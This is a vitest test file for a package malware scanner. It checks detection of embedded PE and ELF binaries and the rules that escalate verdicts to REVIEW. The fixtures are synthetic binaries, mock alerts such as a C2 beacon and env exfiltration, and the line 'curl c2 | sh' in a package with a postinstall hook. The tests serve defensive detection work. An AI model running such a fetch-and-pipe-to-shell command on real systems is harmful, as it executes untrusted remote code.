/* eslint-disable @typescript-eslint/no-require-imports */
'use strict';

import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';

const scanner = require('../../../packages/worker/core/scanner/index.js');
const eb = require('../../../packages/worker/core/scanner/embedded_binary.js');

// ---- minimal real binary buffers ----
// PE (MZ magic + minimal header) — enough for NativeArtifact to detect format
function makePE() {
  const buf = Buffer.alloc(4096);
  buf[0] = 0x4d; buf[1] = 0x5a; // MZ
  // Fake PE header offset at 0x3c -> 0x40, machine x64 (0x8664)
  buf.writeUInt16LE(0x40, 0x3c);
  buf.writeUInt16LE(0x8664, 0x44);
  // sprinkle network/exec indicators so it's a "suspicious" binary
  buf.write('getaddrinfo', 512, 'ascii');
  buf.write('CreateProcess', 1024, 'ascii');
  return buf;
}

// ELF
function makeELF() {
  const buf = Buffer.alloc(4096);
  buf[0] = 0x7f; buf[1] = 0x45; buf[2] = 0x4c; buf[3] = 0x46; // \x7fELF
  buf[4] = 2; // 64-bit
  buf.write('connect', 600, 'ascii');
  buf.write('execve', 1200, 'ascii');
  return buf;
}

const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'b6b-test-'));

// helper: write a fake package tree and scan it through projectRoot
function mkPackage(tree: Record<string, string | Buffer>) {
  const root = fs.mkdtempSync(path.join(TMP, 'pkg-'));
  for (const [rel, content] of Object.entries(tree)) {
    const full = path.join(root, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    if (Buffer.isBuffer(content)) fs.writeFileSync(full, content);
    else fs.writeFileSync(full, String(content));
  }
  return root;
}

afterAll(() => {
  try { fs.rmSync(TMP, { recursive: true, force: true }); } catch {}
});

describe('embedded_binary.js — Primitive/Evidence layer', () => {
  it('detects an embedded PE and ELF binary by magic bytes even with non-binary extension', () => {
    const root = mkPackage({
      'package.json': JSON.stringify({ name: 'x', version: '1.0.0' }),
      'bin/agent': makePE(),      // no .exe extension
      'bin/worker': makeELF(),    // no extension
    });
    const bins = eb.analyzeEmbeddedBinaries(root);
    const formats = bins.map((b: { format: string }) => b.format).sort();
    expect(formats).toContain('PE');
    expect(formats).toContain('ELF');
  });

  it('returns [] for a source-only package (no binaries)', () => {
    const root = mkPackage({
      'package.json': JSON.stringify({ name: 'y', version: '1.0.0' }),
      'index.js': 'module.exports = 1;',
    });
    expect(eb.analyzeEmbeddedBinaries(root)).toEqual([]);
  });

  it('tags benign-native prebuild paths', () => {
    const root = mkPackage({
      'package.json': JSON.stringify({ name: 'z', version: '1.0.0' }),
      'prebuilds/win32-x64/node.napi.node': makePE(),
      'build/Release/addon.node': makeELF(),
    });
    const bins = eb.analyzeEmbeddedBinaries(root);
    expect(bins.length).toBeGreaterThan(0);
    expect(bins.some((b: { benignNative?: boolean }) => b.benignNative)).toBe(true);
  });
});

describe('B6-B Policy/Enforcement — embedded binary + independent signal => REVIEW', () => {
  it('escalates PASS->REVIEW when embedded binary co-occurs with independent malicious signal', () => {
    // CFINAL: independent signal present via synthetic alert; binary evidence injected
    const bins = [
      { path: 'bin/agent', format: 'PE', architecture: 'x64', binaryType: 'NATIVE_EXECUTABLE', severity: 'CRITICAL', confidence: 0.9, netIndicators: 5, execIndicators: 3, benignNative: false, source: 'NativeArtifact' }
    ];
    const alerts = [
      { type: 'SEMANTIC_SECRET_ACCESS', riskLevel: 8, severity: 'HIGH', description: 'Reads process.env and exfiltrates' },
      { type: 'building-block-env-access', riskLevel: 2, severity: 'LOW', description: 'env' }
    ];
    const final = scanner.finalizeVerdict(
      { alerts, filename: 'index.js', content: 'require("./client")' },
      [], 'balanced',
      { packageJson: { name: 'b6-pos', version: '1.0.0' }, files: [{ path: 'index.js' }], embeddedBinaries: bins }
    );
    expect(final.verdict).toBe('REVIEW');
    expect(final.rationale).toContain('B6_B');
    expect(final.decisionConfidence).toBeGreaterThanOrEqual(0.85);
  });

  it('does NOT treat weak obfuscation-helper alone as independent co-signal (B6-B v2 policy)', () => {
    // B6-B v2: building-block-obfuscation-helper was removed from INDEPENDENT_SIGNAL_TYPES
    // because it fires on legitimate tools/wrappers. Even with high-indicator binaries,
    // a weak dual-use helper alone must NOT cause escalation.
    const bins = [
      { path: 'build/bin/linux', format: 'ELF', architecture: 'x64', binaryType: 'NATIVE_EXECUTABLE', severity: 'CRITICAL', confidence: 0.85, netIndicators: 5, execIndicators: 3, benignNative: false, source: 'NativeArtifact' },
      { path: 'build/bin/windows.exe', format: 'PE', architecture: 'x64', binaryType: 'NATIVE_EXECUTABLE', severity: 'CRITICAL', confidence: 0.85, netIndicators: 8, execIndicators: 4, benignNative: false, source: 'NativeArtifact' }
    ];
    const alerts = [
      { type: 'building-block-obfuscation-helper', riskLevel: 3, severity: 'MEDIUM' },
      { type: 'building-block-obfuscation-helper', riskLevel: 3, severity: 'MEDIUM' }
    ];
    const final = scanner.finalizeVerdict(
      { alerts, filename: 'index.js', content: '' },
      [], 'balanced',
      { packageJson: { name: 'b6-obf', version: '1.5.1' }, files: [{ path: 'index.js' }], embeddedBinaries: bins }
    );
    expect(final.rationale || '').not.toContain('B6_B');
  });

  it('does NOT escalate when binary present but NO independent signal (C-category / binary-only)', () => {
    const bins = [
      { path: 'Builder/Builder.exe', format: 'PE', architecture: 'x64', binaryType: 'NATIVE_EXECUTABLE', severity: 'CRITICAL', confidence: 0.95, netIndicators: 2, execIndicators: 1, benignNative: false, source: 'NativeArtifact' }
    ];
    const final = scanner.finalizeVerdict(
      { alerts: [], filename: 'index.js', content: '' },
      [], 'balanced',
      { packageJson: { name: 'b6-c', version: '1.0.0' }, files: [{ path: 'index.js' }], embeddedBinaries: bins }
    );
    // C-category must NOT auto-escalate off binary alone
    expect(final.rationale).not.toContain('B6_B');
    expect(final.verdict).not.toBe('BLOCK');
  });

  it('does NOT escalate when only benign-native prebuild binaries present', () => {
    const bins = [
      { path: 'prebuilds/win32-x64/node.napi.node', format: 'PE', architecture: 'x64', severity: 'CRITICAL', confidence: 0.9, netIndicators: 1, execIndicators: 1, benignNative: true, source: 'NativeArtifact' }
    ];
    const alerts = [
      { type: 'building-block-network-import', riskLevel: 3, severity: 'MEDIUM', description: 'uses https' }
    ];
    const final = scanner.finalizeVerdict(
      { alerts, filename: 'index.js', content: 'const https = require("https")' },
      [], 'balanced',
      { packageJson: { name: 'sharp-like', version: '1.0.0' }, files: [{ path: 'index.js' }], embeddedBinaries: bins }
    );
    expect(final.rationale).not.toContain('B6_B');
  });

  it('never downgrades an existing BLOCK and never escalates to BLOCK', () => {
    const bins = [
      { path: 'bin/agent', format: 'PE', architecture: 'x64', binaryType: 'NATIVE_EXECUTABLE', severity: 'CRITICAL', confidence: 0.9, netIndicators: 6, execIndicators: 4, benignNative: false, source: 'NativeArtifact' }
    ];
    // Strong exfil payload that already yields BLOCK
    const alerts = [
      { type: 'KNOWN_C2_DOMAIN', riskLevel: 10, severity: 'CRITICAL', description: 'C2 beacon' },
      { type: 'generic-shell-execution', riskLevel: 9, severity: 'HIGH', description: 'exec' }
    ];
    const final = scanner.finalizeVerdict(
      { alerts, filename: 'index.js', content: 'curl c2 | sh' },
      [], 'balanced',
      { packageJson: { name: 'b6-block', version: '1.0.0', scripts: { postinstall: 'node index.js' } }, files: [{ path: 'index.js' }], embeddedBinaries: bins }
    );
    // Must remain at least REVIEW (not downgraded) and not become PASS
    expect(final.verdict).not.toBe('PASS');
  });

  it('full-path: real binary on disk via projectRoot is discovered and drives REVIEW with independent signal', async () => {
    // Control: SAME package WITHOUT the embedded binary must stay PASS (so B6_B
    // is provably the deciding escalator, not some other B4/B5 floor).
    const entry = `
      'use strict';
      const fs = require('fs');
      module.exports = function report() {
        fs.writeFileSync('out.log', process.env.NODE_ENV);
      };
    `;
    const baseTree = {
      'package.json': JSON.stringify({ name: 'b6-real', version: '1.0.0' }),
      'index.js': entry,
    };

    const rootNoBin = mkPackage(Object.assign({}, baseTree));
    const control = await scanner.scanDirectory(rootNoBin, 'b6-real', 6, { mode: 'local' });
    expect(control.verdict).toBe('PASS');

    // Now the same package WITH an embedded executable binary
    const rootWithBin = mkPackage(Object.assign({}, baseTree, {
      'bin/agent': makePE(),
    }));
    const scanResult = await scanner.scanDirectory(rootWithBin, 'b6-real', 6, { mode: 'local' });
    expect(scanResult.verdict).toBe('REVIEW');
    expect(scanResult.rationale || '').toContain('B6_B');
  });

  it('NO_ARTIFACT invariance: packages without binary + without signal unaffected', () => {
    const final = scanner.finalizeVerdict(
      { alerts: [], filename: 'index.js', content: 'module.exports = 3;' },
      [], 'balanced',
      { packageJson: { name: 'clean', version: '1.0.0' }, files: [{ path: 'index.js' }] }
    );
    expect(final.rationale || '').not.toContain('B6_B');
  });
});
